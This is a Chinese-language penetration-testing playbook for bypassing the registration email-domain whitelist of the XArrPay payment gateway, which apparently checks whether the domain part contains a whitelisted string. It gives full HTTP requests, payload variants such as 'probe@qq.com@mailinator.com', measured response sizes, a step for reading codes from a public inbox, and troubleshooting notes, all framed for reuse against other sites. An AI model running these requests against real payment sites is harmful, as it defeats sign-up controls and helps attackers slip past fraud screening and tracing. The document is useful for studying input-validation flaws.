# XArrPay 注册邮箱域名白名单「子串包含」判定绕过（两种形态）

## 前置条件
- 目标为 XArrPay / 易支付系网关（Go 单体），存在 `POST /api/register/email` 邮箱发码接口
- 注册开关链：`reg_enable` → `reg_email_option` → `reg_email_white_hosts`
- 白名单形态：`[qq.com,163.com,gmail.com]`（各站可能不同，基线响应会直接回吐全量）
- 零账号 / 零 Cookie / 零 Token；`Content-Type: application/json`
- **curl 必须 `-sSk --noproxy '*'` 直连**（平台 mitm 代理对该类域常 TLS EOF/502，会得出全阴性假结论）
- 串行，间隔 ≥3s；发码为真实外发，不要压测
- 形态 A 需自备一个可控权威域（配真实 MX）；形态 B 不需要任何域名，只要一个公共可读收件箱

## 两种形态对照
| 形态 | 邮箱写法 | 依赖 | 实际投递落点 |
|---|---|---|---|
| A 自控子域 | `probe@qq.com.<自控域>` | 自控域 + 真实 MX | `<自控域>`（自己收） |
| B 多 @ 头部 | `probe@qq.com@<公共收件域>` | 无，公共 inbox 即可（mailinator 实测） | `<公共收件域>`（任何知道 inbox 名的人可匿名读） |

形态 B 优先级更高：零成本、纯匿名、不需要 DNS 与 MX。

## 请求与判据（顺序不能改）

### ① 基线：非白名单域被拒，并顺带回吐白名单数组
```http
POST /api/register/email HTTP/1.1
Host: <xarrpay-host>
Content-Type: application/json
Origin: https://<xarrpay-host>
Referer: https://<xarrpay-host>/register

{"email":"probe1@<非白名单域>","lot_number":"x","captcha_output":"x","pass_token":"x","gen_time":"1"}
```
实测响应：`HTTP 200 / 140B`
```json
{"code":502,"message":"当前不允许此域名邮箱进行注册,请使用[qq.com,163.com,gmail.com]进行注册","data":{},"redirect":""}
```
> 附带价值：这是**匿名可读的配置 oracle**，一次请求拿到本站白名单全量。

### ② 阴性对照：本地部分（@ 之前）含白名单串 / 大小写变体 → 不命中
```http
{"email":"qq.com@<非白名单域>",...}
{"email":"xqq.com@<非白名单域>",...}
{"email":"x@Qq.Com@mailinator.com",...}
```
实测：均 `200 / 140B`，与基线逐字节同形。
→ 证明判定落在 `@` **之后的域名侧**，且**大小写敏感**；同时排除「任意子域都放行」的误判。

### ③-A 绕过（机理交叉验证）：白名单域作前缀的自控子域
```http
{"email":"probe2@qq.com.<自控域>",...}
```
实测：`HTTP 200 / 68B`
```json
{"code":502,"message":"请输入验证码","data":{},"redirect":""}
```
换第二个白名单项 `probe3@163.com.<自控域>` 同形复现。

### ③-B 绕过（零成本主流形态）：多 @ 头部，投递落到公共收件域
```http
{"email":"probe144542@qq.com@mailinator.com",...}
```
实测：`HTTP 200 / 68B`，与 ③-A 同形，域名拒绝文案消失。

实测同样翻为 68B 的其它写法（说明切分/包含逻辑很宽松）：
```
"probe144542@qq.com"@mailinator.com
probe144542@qq.com,m@mailinator.com
probe144542@qq.com;m@mailinator.com
x@qq.com.
x@@qq.com
```
> 注意：后两种（`x@qq.com.` / `x@@qq.com`）只是**校验被穿透**的证据，其投递域分别是 `qq.com.` 与 `qq.com`，不具备可收信性；可收信的形态只有前四种。

### ④ 收信侧可用性（形态 B 的落点）
```http
GET /api/v2/domains/public/inboxes/probe144542@qq.com HTTP/1.1
Host: www.mailinator.com
Accept: application/json
```
实测：`HTTP 200 / 48B`
```json
{"msgs":[],"domain":"public","to":"probe144542@qq.com"}
```
mailinator 匿名 API 接受含 `@` 的 inbox 名、无鉴权可读 → 该落点「可控可读」。
`msgs` 为空是因为极验未解、尚未真正发出验证码，不代表投递不可达（见「未验证项」）。

## 机理
服务端对邮箱做 `genSplit`（按 **首个 `@`** 切分）取「之后整段」作为域名串，再逐项调用
`strings.Index(email_domain, white_host)` 判「子串包含」，而不是域等值 / 后缀等值。

- 形态 A：`qq.com.<自控域>` 里含子串 `qq.com` → 命中
- 形态 B：`qq.com@mailinator.com`（首个 @ 之后整段）里含子串 `qq.com` → 命中

**通用判据（可迁移到任何邮箱白名单实现）**：校验用的「域名」取自**第一个** `@` 之后，
而 SMTP 实际投递域由**最后一个** `@` 决定。两者不是同一个字符串 → 校验域 ≠ 投递域。
离线反汇编 `RegisterEmailCode @0xf7c500` 与本结论吻合。

## 安全边界（写报告时必须说清）
- 形态 A：`qq.com.<自控域>` 的权威 DNS 域仍是自控域，全程未向真实 `qq.com` / `163.com` 投递任何字节
- 形态 B：投递落在公共可读 inbox，**谁都知道 inbox 名就能读到验证码** → 该账号本质上是「公开账号」，不要在其上承载任何真实凭据或后续资产，测完即弃
- 两种形态都不是「劫持他人邮箱」，而是**绕过「只允许公共邮箱注册」的产品限制**：降低注册接口防护门槛、绕开对公共邮箱域的风控与溯源
- 本条的产出边界：68B「请输入验证码」只证明**域名白名单这一道门**被穿透；真正发码仍受极验（localVerify scene=1）闸门约束，要走到收码建号还需另配人机校验绕过

## 未验证项（复用时先补）
- 形态 B 的首个真实验证码能否实际投递到 mailinator 该 inbox（需先解开极验触发发码，再用 `msgs` 是否非空确认）
- 部分 MTA 会拒收 local part 含 `@` 的地址；若目标侧发信通道严格，可能出现「校验通过但发信失败（502/发信异常）」

## 证伪条件
- `probe@qq.com@mailinator.com` 仍返回 `140B` 白名单文案 → 该站已按最后一个 `@` 切分或加了格式校验（`net/mail.ParseAddress` / 正则），本条作废
- 若返回 68B 但收信侧始终收不到，且目标日志显示投递到 `probe@qq.com` → 说明投递侧也按首个 `@` 解析，属于投递错位而非绕过，需重新定性

## 常见失败原因
| 现象 | 原因 |
|---|---|
| curl 返回 000 / TLS EOF | 走了平台 mitm 代理，必须 `--noproxy '*'` |
| ③ 仍 140B | `@` 前后写反、只在本地部分塞白名单串、用了大小写变体（`Qq.Com` 实测不放行）、目标已改为等值/HasSuffix、或该站白名单里没有 `qq.com` |
| ① 就返回 68B 或别的码 | 该站注册开关链不同（`reg_email_option` 关闭、或压根不校验白名单），先重读基线文案 |
| 只测一发就下结论 | 缺基线或缺阴性对照，把「一切请求都过」误判成绕过 |
| 形态 B 收到 68B 但收不到码 | 极验未解未真正发码；或目标发信通道拒收 local part 含 `@` 的地址 |